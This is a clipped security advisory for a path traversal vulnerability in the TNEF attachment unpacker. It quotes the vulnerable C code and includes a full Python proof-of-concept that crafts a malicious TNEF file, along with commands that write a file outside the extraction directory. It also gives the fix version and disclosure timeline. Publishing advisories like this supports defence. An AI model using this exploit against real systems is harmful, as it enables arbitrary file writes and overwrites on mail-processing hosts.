---
title: TNEF <= 1.4.18 PATH TRAVERSAL WITH --USE-PATHS ALLOWS FILE WRITES OUTSIDE THE EXTRACTION DIRECTORY
source: https://www.rcesecurity.com/advisories/cve-2026-137726/
source_host: www.rcesecurity.com
clip_date: 2026-12-28T23:57:39+08:00
trace_id: 9e09cafc-cb85-43e7-ac99-838315e2eea9
content_hash: c9d026cb48655d4da67503730698532150c1ee6c67cc4983ed38681a58d47e30
status: synced
tags: []
series: null
feed_source: RCE Security·漏洞研究
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44475244-d011-816c-89a8-d67418e7864a
ioc:
  cves:
    - CVE-2026-137726
  cwes:
    - CWE-22
  hashes:
    - 9a7d997b0cf7947ceae89d418bf5a60836483407
  domains: []
  tools: []
  techniques: []
---

## ADVISORY INFORMATION

-   **Product**: TNEF
-   **Vendor URL**: [https://github.com/verdammelt/tnef](https://github.com/verdammelt/tnef)
-   **CWE**: Path Traversal \[CWE-22\]
-   **Date found**: 2026-11-12
-   **Date published**: 2026-12-28
-   **CVSSv4 Score**: 9.3 (CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:H/VA:N/SC:H/SI:H/SA:H)
-   **CVE**: CVE-2026-137726

## CREDITS

This vulnerability was discovered and researched by Julien Ahrens from RCE Security GmbH.

## VERSIONS AFFECTED

TNEF version 1.4.18 and below

## INTRODUCTION

TNEF is a program for unpacking MIME attachments of type “application/ms-tnef”. This is a Microsoft only attachment. TNEF stands “Transport Neutral Encapsulation Format”. Due to the proliferation of Microsoft Outlook and Exchange mail servers, more and more mail is encapsulated into this format. The TNEF program allows one to unpack the attachments which were encapsulated into the TNEF attachment. Thus alleviating the need to use Microsoft Outlook to view the attachment.

(from the vendor’s homepage)

## VULNERABILITY DETAILS

The TNEF attachment filename handling in `munge_fname()` permits parent-directory segments to survive when `--use-paths` is enabled. An unauthenticated attacker with the ability to supply a TNEF archive to a workflow that extracts attachments using `--use-paths` can create a file outside the chosen extraction directory (or current working directory if `-C` is omitted). If the workflow also uses `--overwrite`, the attacker can replace an existing file.

In `src/path.c:336-350`, the attachment name is split at the last backslash and backslashes in the directory portion are changed to forward slashes, preserving `..` components:

```c
dir = strdup(fname);
base = rindex(dir, (int)'\\');
base++;
*base = '\0';
for (p = dir; *p; p++)
{
    if (*p == '\\') *p = '/';
}
```

In `src/path.c:388-394`, only the basename is sanitized, and it is then rejoined with the unchanged directory:

```c
base = sanitize_filename(base);
p = concat_fname(dir, base);
```

Finally, `src/file.c:85` joins this path to the caller-selected extraction directory when provided (otherwise `concat_fname` uses the path as-is), and `src/file.c:129` opens it:

```c
path = concat_fname(directory, file->path);
fp = fopen(path, "wb");
```

## PROOF OF CONCEPT

The following Python script creates a TNEF attachment whose filename contains `..` directory segments:

```python
#!/usr/bin/env python3
"""
Create a TNEF attachment with a supplied traversal filename and file data.
Usage: python3 poc_path_traversal.py '../../../../../../rcesec.txt' ./rcesec.txt
"""

import argparse
from pathlib import Path
import re
import struct

def attribute(name, kind, data):
    if len(data) > 0xFFFFFFFF:
        raise ValueError("attribute exceeds the TNEF 32-bit length limit")
    return (struct.pack("<BHHI", 2, name, kind, len(data))
            + data + struct.pack("<H", sum(data) & 0xFFFF))

def output_path():
    base = Path("poc-traversal.tnef")
    if not base.exists():
        return base
    number = 1
    while True:
        candidate = Path(f"poc-traversal-{number}.tnef")
        if not candidate.exists():
            return candidate
        number += 1

def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("traversal_path", help="relative attachment path, such as ../../test")
    parser.add_argument("content_file", type=Path, help="local file whose bytes become the attachment")
    args = parser.parse_args()

    supplied = args.traversal_path
    if supplied.startswith(("/", "\\")) or ":" in supplied:
        parser.error("traversal path must be relative")
    embedded = supplied.replace("/", "\\")
    parts = embedded.split("\\")
    if len(parts) < 2 or not all(part for part in parts) or ".." not in parts[:-1]:
        parser.error("traversal path must contain a .. directory segment and a filename")
    if any(c in embedded for c in '*?"<>|') or any(ord(c) < 32 or ord(c) > 126 for c in embedded):
        parser.error("traversal path contains a character rejected by tnef")
    if not re.fullmatch(r"[A-Za-z0-9._-]+", parts[-1]):
        parser.error("destination filename must use ASCII letters, digits, '.', '_', or '-'")

    content = args.content_file.read_bytes()
    payload = (struct.pack("<IH", 0x223E9F78, 0x1234)
               + attribute(0x9002, 6, bytes(14))
               + attribute(0x8010, 1, embedded.encode("ascii") + b"\0")
               + attribute(0x800F, 6, content))
    output = output_path()
    with output.open("xb") as out:
        out.write(payload)

    print(f"Created: {output.resolve()}")
    print(f"Embedded filename: {embedded}")
    print(f"Attachment bytes: {len(content)}")

if __name__ == "__main__":
    main()
```

Create the crafted TNEF file and extract it with `--use-paths`:

```bash
python3 poc_path_traversal.py "../../../../tmp/rcesec.txt" rcesec.txt
tnef --use-paths poc-traversal.tnef
```

The attachment is written to `../../../../tmp/rcesec.txt` relative to the extraction base (the current working directory here), i.e. outside the extraction directory. With `--overwrite`, an existing file at that location is replaced.

## SOLUTION

Update TNEF to version 1.5.0 which fixes this vulnerability

## REPORT TIMELINE

-   2026-11-16: Discovery of the vulnerability
-   2026-11-16: Sent vulnerability details to project maintainer
-   2026-11-22: Maintainer fixes this vulnerability in commit 9a7d997b0cf7947ceae89d418bf5a60836483407
-   2026-11-27: RedHat (responsible CNA) assigns CVE-2026-137726
-   2026-12-28: Public Disclosure
